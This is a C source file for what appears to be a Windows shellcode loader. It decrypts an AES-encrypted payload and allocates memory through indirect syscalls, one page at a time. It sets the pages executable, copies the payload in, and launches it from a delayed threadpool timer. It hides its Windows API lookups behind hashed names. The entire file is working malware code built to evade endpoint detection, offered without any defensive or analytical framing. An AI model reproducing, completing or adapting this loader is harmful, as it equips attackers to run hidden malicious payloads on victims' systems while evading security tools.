#include <windows.h>
#include "Structs.h"
#include "Common.h"
#include "typedef.h"
#include "Aes.h"

extern NT_API g_CfgData;

#define		PAGE_SIZE					4096
#define		SET_TO_MULTIPLE_OF_4096(X)	( ((X) + 4095) & (~4095) )

BOOL FetchAesConfAndDecrypt(IN PBYTE pPayloadBuffer, IN OUT SIZE_T* sPayloadSize, OUT PBYTE* ppDecryptedPayload) {

	BOOL			bResult = FALSE;
	AES256_CBC_ctx	CtAesCtx = { 0 };
	BYTE			pAesKey[KEY_SIZE] = { 0 };
	BYTE			pAesIv[IV_SIZE] = { 0 };
	ULONG_PTR		uAesKeyPtr = NULL,
		uAesIvPtr = NULL;

	uAesKeyPtr = ((pPayloadBuffer + *sPayloadSize) - (KEY_SIZE + IV_SIZE));
	uAesIvPtr = ((pPayloadBuffer + *sPayloadSize) - IV_SIZE);

	Memcpy(pAesKey, uAesKeyPtr, KEY_SIZE);
	Memcpy(pAesIv, uAesIvPtr, IV_SIZE);

	*sPayloadSize = *sPayloadSize - (KEY_SIZE + IV_SIZE);

	AES256_CBC_init(&CtAesCtx, pAesKey, pAesIv);
	if (!AES256_CBC_decrypt(&CtAesCtx, pPayloadBuffer, *sPayloadSize, ppDecryptedPayload))
		goto _FUNC_CLEANUP;

	*ppDecryptedPayload = HeapReAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, *ppDecryptedPayload, SET_TO_MULTIPLE_OF_4096(*sPayloadSize));
	if (*ppDecryptedPayload == NULL) {
		goto _FUNC_CLEANUP;
	}


	bResult = TRUE;

_FUNC_CLEANUP:
	HeapFree(GetProcessHeap(), 0x00, pPayloadBuffer);	// Free allocated heap in 'GetResourcePayload' function
	return bResult;
}



BOOL ProcessData(IN PBYTE pPayloadBuffer, IN SIZE_T sPayloadSize, OUT PBYTE* pInjectedPayload) {

	PBYTE		pDecryptedPayload = NULL;

	if (!FetchAesConfAndDecrypt(pPayloadBuffer, &sPayloadSize, &pDecryptedPayload)) {
		return FALSE;
	}

	NTSTATUS	STATUS = 0x00;
	SIZE_T		sNewPayloadSize = SET_TO_MULTIPLE_OF_4096(sPayloadSize),
		sChunkSize = PAGE_SIZE;
	DWORD		ii = sNewPayloadSize / PAGE_SIZE,
		dwOldPermissions = 0x00;
	PVOID		pAddress = NULL,
		pTmpAddress = NULL;
	PBYTE		pTmpPayload = NULL;


	if (!g_CfgData.bInit)
		return FALSE;

	sNewPayloadSize = sNewPayloadSize + PAGE_SIZE;

	SET_SYSCALL(g_CfgData.NtAllocateVirtualMemory);
	if (!NT_SUCCESS(STATUS = RunSyscall(NtCurrentProcess(), &pAddress, 0, &sNewPayloadSize, MEM_RESERVE, PAGE_READONLY))) {
		return FALSE;
	}


	sNewPayloadSize = sNewPayloadSize - PAGE_SIZE;
	pAddress = (PVOID)((ULONG_PTR)pAddress + PAGE_SIZE);


	pTmpAddress = pAddress;

	for (DWORD i = 0; i < ii; i++) {

		SET_SYSCALL(g_CfgData.NtAllocateVirtualMemory);
		if (!NT_SUCCESS(STATUS = RunSyscall(NtCurrentProcess(), &pTmpAddress, 0, &sChunkSize, MEM_COMMIT, PAGE_READWRITE))) {
			return FALSE;
		}

		pTmpAddress = (PVOID)((ULONG_PTR)pTmpAddress + sChunkSize);
	}

	pTmpAddress = pAddress;

	for (DWORD i = 0; i < ii; i++) {
		SET_SYSCALL(g_CfgData.NtProtectVirtualMemory);
		if (!NT_SUCCESS(STATUS = RunSyscall(NtCurrentProcess(), &pTmpAddress, &sChunkSize, PAGE_EXECUTE_READWRITE, &dwOldPermissions))) {
			return FALSE;
		}

		pTmpAddress = (PVOID)((ULONG_PTR)pTmpAddress + sChunkSize);
	}

	pTmpAddress = pAddress;
	pTmpPayload = pDecryptedPayload;

	for (DWORD i = 0; i < ii; i++) {

		Memcpy(pTmpAddress, pTmpPayload, PAGE_SIZE);

		pTmpPayload = (PBYTE)((ULONG_PTR)pTmpPayload + PAGE_SIZE);
		pTmpAddress = (PBYTE)((ULONG_PTR)pTmpAddress + PAGE_SIZE);
	}



	*pInjectedPayload = pAddress;
	return TRUE;
}




static VOID NTAPI PayloadTimerCallback(PTP_CALLBACK_INSTANCE Instance, PVOID Context, PTP_TIMER Timer) {
	CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)Context, NULL, 0, NULL);
}

VOID RunModule(IN PVOID pInjectedPayload) {

	TP_CALLBACK_ENVIRON		tpCallbackEnv = { 0 };
	FILETIME				FileDueTime = { 0 };
	ULARGE_INTEGER			ulDueTime = { 0 };
	PTP_TIMER				ptpTimer = NULL;

	if (!pInjectedPayload)
		return;

	fnCreateThreadpoolTimer				pCreateThreadpoolTimer = (fnCreateThreadpoolTimer)GetProcAddressH(GetModuleHandleH(kernel32dll), CreateThreadpoolTimerSDBM);
	fnSetThreadpoolTimer				pSetThreadpoolTimer = (fnSetThreadpoolTimer)GetProcAddressH(GetModuleHandleH(kernel32dll), SetThreadpoolTimerSDBM);
	fnWaitForSingleObject				pWaitForSingleObject = (fnWaitForSingleObject)GetProcAddressH(GetModuleHandleH(kernel32dll), WaitForSingleObjectSDBM);

	if (!pCreateThreadpoolTimer || !pSetThreadpoolTimer || !pWaitForSingleObject) {
		return;
	}

	InitializeThreadpoolEnvironment(&tpCallbackEnv);

	if (!(ptpTimer = pCreateThreadpoolTimer(PayloadTimerCallback, pInjectedPayload, &tpCallbackEnv))) {
		return;
	}

	ulDueTime.QuadPart = (ULONGLONG)-(PAYLOAD_EXEC_DELAY * 10 * 1000 * 1000);
	FileDueTime.dwHighDateTime = ulDueTime.HighPart;
	FileDueTime.dwLowDateTime = ulDueTime.LowPart;

	pSetThreadpoolTimer(ptpTimer, &FileDueTime, 0x00, 0x00);

	pWaitForSingleObject((HANDLE)-1, INFINITE);
}

